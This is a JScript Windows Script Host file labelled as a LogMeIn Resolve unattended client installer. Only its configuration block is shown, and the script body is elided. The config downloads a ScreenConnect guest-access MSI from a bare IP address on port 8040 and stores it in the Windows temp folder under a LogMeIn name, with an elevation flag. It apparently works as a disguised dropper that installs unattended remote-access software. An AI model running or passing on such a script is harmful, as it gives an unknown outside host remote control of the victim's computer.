// ============================================================================
// ScreenConnect / LogMeIn Resolve unattended client installer
// Host: Windows Script Host (JScript) - save as Install-Client.js, run with
//       wscript.exe Install-Client.js
// ============================================================================

(function () {
    "use strict";

    // ------------------------------------------------------------------
    // 1. Configuration
    // ------------------------------------------------------------------
    var CONFIG = {
        msiUrl:      "http://104.238.34.200:8040/Bin/ScreenConnect.ClientSetup.msi?e=Access&y=Guest",
        tempDir:     "C:\\Windows\\Temp",
        msiPath:     "C:\\Windows\\Temp\\LogMeInResolve_Unattended.msi",
        installLog:  "C:\\Windows\\Temp\\LogMeIn_MSI.log",
        scriptLog:   "C:\\Windows\\Temp\\LogMeIn_Install.log",
        minMsiBytes: 10240,
        httpTimeoutMs: 60000,
        downloadAttempts: 3,
        elevateFlag: "elevated",
        exitCodeFile: "C:\\Windows\\Temp\\LogMeIn_Install.exit"
    };
    ...
})();
